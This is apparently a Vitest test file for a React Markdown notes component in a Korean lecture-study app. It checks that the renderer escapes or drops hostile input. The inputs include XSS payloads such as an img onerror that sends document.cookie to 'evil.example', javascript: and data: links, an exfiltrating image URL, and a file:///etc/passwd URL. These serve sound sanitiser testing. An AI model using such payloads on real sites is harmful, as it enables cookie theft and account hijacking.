import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { Notes, safeUrl } from './Notes.tsx';

const render = (markdown: string) => renderToStaticMarkup(<Notes markdown={markdown} />);

describe('Notes', () => {
  it('renders Markdown structure', () => {
    const html = render(
      '# 개요\n\n- **프로세스**: 실행 중인 프로그램\n\n| 항목 | 값 |\n|---|---|\n| 쪽 | 12 |\n\n`code`',
    );
    expect(html).toContain('<h1>개요</h1>');
    expect(html).toContain('<strong>프로세스</strong>');
    expect(html).toContain('<table>');
    expect(html).toContain('<td>12</td>');
    expect(html).toContain('<code>code</code>');
  });

  it('shows HTML written in the notes as text and creates no element from it', () => {
    const html = render(
      [
        'before <script>alert(document.cookie)</script> after',
        '',
        '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">',
        '',
        '<iframe src="https://evil.example"></iframe>',
        '',
        '<a href="javascript:alert(1)" onclick="alert(2)">click</a>',
        '',
        '<style>body{display:none}</style>',
        '',
        '<form action="https://evil.example"><input name="key"></form>',
      ].join('\n'),
    );
    // Every element in the output, with its attributes: the wrapper and paragraphs, nothing else.
    const elements = html.match(/<[a-z][^>]*>/g) ?? [];
    expect(new Set(elements)).toEqual(new Set(['<div class="notes">', '<p>']));
    // The author's text is still there to read, escaped.
    expect(html).toContain('&lt;script&gt;alert(document.cookie)&lt;/script&gt;');
  });

  it('never loads an image: an image address can carry the notes to another server', () => {
    const html = render('![secret](https://evil.example/pixel?notes=everything)\n\n![](data:image/png;base64,AAAA)');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('[그림: secret]');
  });

  it('keeps only http(s) link targets and opens them without a referrer or an opener', () => {
    const html = render(
      [
        '[ok](https://example.org/a?b=1)',
        '[js](javascript:alert(1))',
        '[JS](JaVaScRiPt:alert(1))',
        '[data](data:text/html,<script>alert(1)</script>)',
        '[vb](vbscript:msgbox(1))',
        '[local](/api/auth/logout)',
        '<https://example.org/auto>',
        '[ref]: javascript:alert(3)',
        '[ref]',
      ].join('\n\n'),
    );
    const hrefs = [...html.matchAll(/href="([^"]*)"/g)].map((m) => m[1]);
    expect(hrefs).toEqual(['https://example.org/a?b=1', 'https://example.org/auto']);
    expect(html).not.toMatch(/javascript:|vbscript:|data:text/i);
    for (const anchor of html.match(/<a [^>]*>/g) ?? []) {
      expect(anchor).toContain('target="_blank"');
      expect(anchor).toContain('rel="noopener noreferrer nofollow"');
    }
    // A link whose target was dropped keeps its words.
    expect(html).toContain('<span>js</span>');
  });
});

describe('safeUrl', () => {
  it('accepts absolute http and https only', () => {
    expect(safeUrl('https://example.org/x')).toBe('https://example.org/x');
    expect(safeUrl(' HTTP://example.org ')).toBe('HTTP://example.org');
    for (const url of [
      'javascript:alert(1)',
      ' javascript:alert(1)',
      'data:text/html,x',
      '//evil.example',
      '/path',
      'mailto:a@b.c',
      'file:///etc/passwd',
      '',
    ]) {
      expect(safeUrl(url), url).toBe('');
    }
  });
});

describe('highlight', () => {
  it('marks ==guessed blanks== and leaves code and stray signs alone', () => {
    const html = render('지구는 ==구형==이다. a == b, `==x==`');
    expect(html).toContain('지구는 <mark>구형</mark>이다. a == b, <code>==x==</code>');
  });

  it('leaves comparisons as text', () => {
    for (const text of [
      'pid == 0이면 자신과 같은 그룹의 모든 프로세스, pid == -1이면 모든 프로세스',
      'pid==0이면 같은 그룹, pid==-1이면 모두',
      'a == b',
      'x !== y 이고 a === b',
      'a <= b == c, d >= e',
      'x ==> y ==> z',
    ]) {
      const html = render(text);
      expect(html, text).not.toContain('<mark>');
      expect(html, text).toContain(text.replaceAll('>', '&gt;').replaceAll('<', '&lt;'));
    }
  });

  it('marks a highlight around other marks and next to Korean', () => {
    expect(render('==중요== 개념')).toContain('<mark>중요</mark> 개념');
    expect(render('==**굵게**== 쓴다')).toContain('<mark><strong>굵게</strong></mark> 쓴다');
    expect(render('**==굵게==**')).toContain('<strong><mark>굵게</mark></strong>');
    expect(render('이 ==단어==다')).toContain('이 <mark>단어</mark>다');
    expect(render('pid == 0이면 ==중요==')).toContain('pid == 0이면 <mark>중요</mark>');
  });

  it('keeps a highlight on one line and leaves code and formulas alone', () => {
    expect(render('==첫 줄\n둘째 줄==')).not.toContain('<mark>');
    const html = render('`a ==b== c` 와 $x ==y== z$ 와 ==참==\n\n```\nif (a ==b==) {}\n```');
    expect(html).toContain('<code>a ==b== c</code>');
    expect(html).toContain('<mark>참</mark>');
    expect(html.match(/<mark>/g)).toHaveLength(1);
    expect(html).toContain('if (a ==b==) {}');
  });
});

describe('Notes of a lecture', () => {
  const lecture = (markdown: string) => renderToStaticMarkup(<Notes markdown={markdown} onPage={() => {}} />);

  it('turns page chips into buttons, one per reference, and leaves code alone', () => {
    const html = lecture('정의 [p.3] 그리고 [p.4–5, p.8]\n\n`a[p.9]`');
    expect(html).toContain('data-chip-page="3" data-chip-last="3"');
    expect(html).toContain('>p.4–5</button>');
    expect(html).toContain('data-chip-page="8"');
    expect(html).not.toContain('[p.3]');
    expect(html).toContain('<code>a[p.9]</code>');
  });

  it('folds an answer, even one with code in it, and keeps an unpaired sign', () => {
    const html = lecture('질문? ‖`(time_t)-1` 반환‖ 끝\n\n홀로 ‖ 남은 표');
    expect(html).toContain('답 보기');
    expect(html).not.toContain('(time_t)-1');
    expect(html).toContain('홀로 ‖ 남은 표');
  });

  it('marks the professor’s words and the cue table', () => {
    const html = lecture('> 「교수님」 시험에 나온다\n\n| 단서 | 정리 |\n|---|---|\n| 왜? | 그래서 |');
    expect(html).toContain('<blockquote class="note-remark">');
    expect(html).toContain('<table class="note-cues">');
  });

  it('sets apart a page the class did not explain and a supplement, and leaves other quotes plain', () => {
    const html = lecture(
      '> 수업에서 설명 안 함\n\n> 보충 (자료·수업에 없음)\n>\n> 표준 사실\n\n> "A process is a program"',
    );
    expect(html).toContain('<blockquote class="note-untaught">');
    expect(html).toContain('<blockquote class="note-extra">');
    expect(html).toContain('<blockquote>\n<p>&quot;A process');
  });

  it('leaves chips and signs as text outside a lecture note', () => {
    expect(render('본문 [p.3] ‖답‖')).toContain('본문 [p.3] ‖답‖');
  });
});

describe('Notes written line by line', () => {
  const lines = (markdown: string) => renderToStaticMarkup(<Notes markdown={markdown} lines />);

  it('shows each line of a model answer on a line of its own', () => {
    // A program's output and the answers of several blanks, as a marking stores them: single line breaks.
    expect(lines('child 1\nparent 1  \nparent 2')).toContain('<p>child 1<br/>\nparent 1<br/>\nparent 2</p>');
    expect(lines('(A) fork()\n(B) **wait**(NULL)\n`exit(0)`')).toContain(
      '<p>(A) fork()<br/>\n(B) <strong>wait</strong>(NULL)<br/>\n<code>exit(0)</code></p>',
    );
  });

  it('keeps lists, code blocks and paragraphs as Markdown makes them', () => {
    const html = lines(
      '순서:\n1. fork\n2. exec\n\n- 부모\n- 자식\n\n```c\nint a;\n\nint b;\n```\n\n둘째 문단 ==강조==\n끝',
    );
    expect(html).toContain('<p>순서:</p>\n<ol>\n<li>fork</li>\n<li>exec</li>\n</ol>');
    expect(html).toContain('<ul>\n<li>부모</li>\n<li>자식</li>\n</ul>');
    expect(html).toContain('int a;\n\nint b;\n');
    expect(html).toContain('<p>둘째 문단 <mark>강조</mark><br/>\n끝</p>');
  });

  it('shows the lines of a past exam question, and leaves a chat answer and a lecture note to Markdown', () => {
    const question = renderToStaticMarkup(
      <Notes markdown={'다음을 채우시오.\n⟦(A)⟧ 값\n⟦(B)⟧ 값'} figure={() => null} />,
    );
    expect(question.match(/<br\/>/g)).toHaveLength(2);
    expect(question.match(/past-blank/g)).toHaveLength(2);
    expect(render('첫 줄\n둘째 줄')).toContain('<p>첫 줄\n둘째 줄</p>');
    expect(renderToStaticMarkup(<Notes markdown={'첫 줄\n둘째 줄'} onPage={() => {}} />)).toContain(
      '<p>첫 줄\n둘째 줄</p>',
    );
  });
});

describe('Notes ranges', () => {
  it('keeps a range written with single tildes as text', () => {
    const html = render('24시간 %H (00~23)와 12시간 %I (01~12), ~~지움~~');
    expect(html).toContain('(00~23)와 12시간 %I (01~12)');
    expect(html).toContain('<del>지움</del>');
  });
});
